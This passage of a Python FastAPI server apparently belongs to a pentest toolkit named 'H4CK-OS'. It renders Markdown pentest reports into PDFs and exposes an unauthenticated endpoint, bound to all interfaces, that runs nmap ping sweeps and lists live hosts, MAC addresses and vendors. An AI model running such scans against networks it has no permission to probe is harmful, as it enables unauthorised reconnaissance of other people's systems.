async def export_pdf(body: PdfInput):
    from fpdf import FPDF
    from fastapi.responses import Response as FastResponse

    class PDF(FPDF):
        def header(self):
            self.set_fill_color(8, 10, 18)
            self.rect(0, 0, 210, 18, "F")
            self.set_font("Helvetica", "B", 10)
            self.set_text_color(229, 229, 231)
            self.set_xy(10, 4)
            self.cell(130, 10, "H4CK-OS — Penetration Test Report")
            self.set_font("Helvetica", "", 8)
            self.set_text_color(100, 100, 120)
            self.set_xy(0, 4)
            self.cell(200, 10, datetime.now().strftime("%Y-%m-%d  CONFIDENCIAL"), align="R")
            self.ln(16)

        def footer(self):
            self.set_y(-14)
            self.set_font("Helvetica", "I", 7)
            self.set_text_color(80, 80, 100)
            self.cell(0, 10, f"CONFIDENCIAL — Página {self.page_no()}", align="C")

    pdf = PDF()
    pdf.set_auto_page_break(auto=True, margin=18)
    pdf.add_page()
    pdf.set_left_margin(14); pdf.set_right_margin(14)

    in_code = False
    for raw_line in body.content.split("\n"):
        line = raw_line.rstrip()
        if line.startswith("```"):
            in_code = not in_code
            continue
        if in_code:
            pdf.set_font("Courier", "", 7.5)
            pdf.set_text_color(180, 220, 180)
            pdf.set_fill_color(14, 18, 30)
            pdf.multi_cell(0, 5, line or " ", fill=True)
            continue
        if line.startswith("# "):
            pdf.set_font("Helvetica", "B", 16); pdf.set_text_color(255, 45, 85)
            pdf.multi_cell(0, 10, line[2:]); pdf.ln(1)
        elif line.startswith("## "):
            pdf.set_font("Helvetica", "B", 13); pdf.set_text_color(10, 132, 255)
            pdf.multi_cell(0, 8, line[3:]); pdf.ln(1)
        elif line.startswith("### "):
            pdf.set_font("Helvetica", "B", 11); pdf.set_text_color(191, 90, 242)
            pdf.multi_cell(0, 7, line[4:])
        elif line.startswith("- ") or line.startswith("* "):
            pdf.set_font("Helvetica", "", 9); pdf.set_text_color(200, 204, 212)
            clean = re.sub(r'\*\*(.+?)\*\*', r'\1', line[2:])
            pdf.multi_cell(0, 6, f"  • {clean}")
        elif line.startswith("|"):
            pdf.set_font("Courier", "", 8); pdf.set_text_color(160, 170, 190)
            pdf.multi_cell(0, 5, line)
        elif line.strip():
            pdf.set_font("Helvetica", "", 9); pdf.set_text_color(170, 174, 180)
            clean = re.sub(r'\*\*(.+?)\*\*', r'\1', line)
            clean = re.sub(r'`(.+?)`', r'\1', clean)
            pdf.multi_cell(0, 6, clean)
        else:
            pdf.ln(2)

    pdf_bytes = bytes(pdf.output())
    return FastResponse(
        content=pdf_bytes,
        media_type="application/pdf",
        headers={"Content-Disposition": f"attachment; filename=reporte_{datetime.now().strftime('%Y%m%d')}.pdf"},
    )

# ── Local network scan ────────────────────────────────────────────────────────
class NetworkScanInput(BaseModel):
    cidr: str

@app.post("/api/network-scan")
async def local_network_scan(body: NetworkScanInput):
    import ipaddress

    async def generate():
        try:
            net = ipaddress.ip_network(body.cidr, strict=False)
        except ValueError as e:
            yield sse({"type": "error", "msg": str(e)}); yield sse({"type": "done"}); return

        if net.num_addresses > 1024:
            yield sse({"type": "error", "msg": "Red muy grande — usa /22 o menor."})
            yield sse({"type": "done"}); return

        yield sse({"type": "progress", "msg": f"Ping scan: {body.cidr}..."})
        loop = asyncio.get_running_loop()
        import nmap
        nm = nmap.PortScanner()
        await loop.run_in_executor(_executor, lambda: nm.scan(hosts=body.cidr, arguments="-sn -T4"))

        hosts = nm.all_hosts()
        yield sse({"type": "progress", "msg": f"{len(hosts)} hosts activos"})
        for h in hosts:
            hd = nm[h]
            hostname = (hd.get("hostnames") or [{}])[0].get("name", "")
            mac = hd.get("addresses", {}).get("mac", "")
            vendor = (hd.get("vendor") or {}).get(mac, "")
            yield sse({"type": "host", "ip": h, "hostname": hostname, "mac": mac, "vendor": vendor})

        yield sse({"type": "done", "total": len(hosts)})

    return StreamingResponse(generate(), media_type="text/event-stream",
                             headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"})


if __name__ == "__main__":
    import uvicorn
    uvicorn.run("server:app", host="0.0.0.0", port=7860, reload=False)
